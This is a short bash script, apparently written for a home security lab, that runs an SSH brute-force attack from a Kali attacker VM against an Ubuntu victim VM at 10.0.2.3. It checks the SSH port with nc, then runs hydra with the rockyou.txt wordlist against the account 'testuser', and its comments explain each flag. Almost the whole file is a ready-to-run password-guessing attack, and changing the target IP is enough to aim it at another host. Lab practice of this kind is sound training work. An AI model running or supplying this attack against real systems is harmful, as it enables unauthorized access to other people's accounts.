#!/bin/bash
# SSH brute-force attack against lab victim VM (Ubuntu, 10.0.2.3)
# Run from Kali Linux attacker VM (10.0.2.4)
#
# Pre-check: confirm SSH port is open before attacking
nc -zv 10.0.2.3 22

# Brute-force the testuser account using the rockyou.txt wordlist
hydra -l testuser -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://10.0.2.3

# Flags:
#   -l testuser   -> target this single username (lowercase L)
#   -P wordlist   -> password list to try (uppercase P)
#   -t 4          -> 4 parallel threads (kept low to avoid crashing the lab VMs)
#   -f            -> fast mode, stop as soon as a valid password is found
#   ssh://10.0.2.3 -> target protocol + victim IP
